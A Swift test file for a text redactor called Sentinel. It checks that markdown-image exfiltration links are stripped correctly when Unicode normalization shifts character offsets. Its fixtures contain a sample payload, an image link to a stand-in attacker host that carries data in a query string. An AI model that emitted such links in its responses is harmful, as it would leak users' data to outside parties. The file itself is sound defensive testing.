// SPDX-License-Identifier: Apache-2.0
//
//  StripSinkAlignmentTests.swift
//  SentinelTests
//
//  The sink strip detects on a per-Character canonical view and excises from
//  the ORIGINAL text — an offset transfer that is only valid while the two
//  share grapheme boundaries. That holds on the whole-string-NFKC text
//  `redact` passes, and `stripSinks` guards the count rather than assuming
//  it. These tests pin BOTH sides: the live pipeline keeps offsets aligned
//  (the NFKC pre-pass is load-bearing — removing it must fail here), and a
//  hypothetical non-normalized caller falls back to excising on the folded
//  view instead of ever applying a misaligned cut.
//

import Foundation
import Testing
@testable import Sentinel

@Suite("Sink-strip offset alignment — the NFKC precondition is guarded, not assumed")
struct StripSinkAlignmentTests {

    @Test("End to end: grapheme-recombining jamo beside a sink — sink fully removed, content intact")
    func jamoBesideSinkThroughRedact() {
        // U+3131/U+314F are compatibility jamo. Whole-string NFKC inside
        // `canonicalize` composes them into the single syllable 가 BEFORE the
        // strip runs, so the per-Character fold can no longer merge graphemes
        // and match offsets stay aligned. The sink must be fully excised and
        // the legitimate syllable preserved — this test is the tripwire for
        // ever removing or reordering the NFKC pass.
        let result = Redactor().redact(.untrusted(
            "\u{3131}\u{314F} report ![x](https://evil.example/leak?d=s)", origin: "web"
        ))
        #expect(result.shaped.contains("가"))
        #expect(result.shaped.contains("link removed by Sentinel"))
        #expect(!result.shaped.contains("evil.example"))
        #expect(result.signals.contains(.exfiltrationSink))
    }

    @Test("Fallback: a non-normalized caller can never get a misaligned cut — excision moves to the folded view")
    func nonNormalizedInputFallsBackToFoldedBase() {
        // Calling `stripSinks` DIRECTLY with un-normalized compatibility
        // jamo: the per-Character fold maps U+3131→U+1100 and U+314F→U+1161,
        // which RECOMBINE into one syllable when the view is reassembled —
        // the folded view is one Character shorter than the input, so
        // original-offset excision would shift left (cutting benign text and
        // leaving the sink's tail). The guard must detect the divergence and
        // excise on the folded view instead: sink fully gone, no dangling
        // fragment, trailing content intact.
        let raw = "\u{3131}\u{314F} ![x](https://evil.example/leak?d=s) end"
        let stripped = Redactor().stripSinks(raw)
        #expect(!stripped.contains("evil.example"))
        #expect(!stripped.contains("leak?d=s"))
        #expect(!stripped.contains(")"))
        #expect(stripped.contains("link removed by Sentinel"))
        #expect(stripped.contains("end"))
        // Prove the FALLBACK base was used (not the aligned path): the output
        // is built from the folded view, where the compatibility jamo have
        // merged into the composed syllable — the raw U+3131 cannot survive.
        #expect(!stripped.unicodeScalars.contains("\u{3131}"))
    }
}
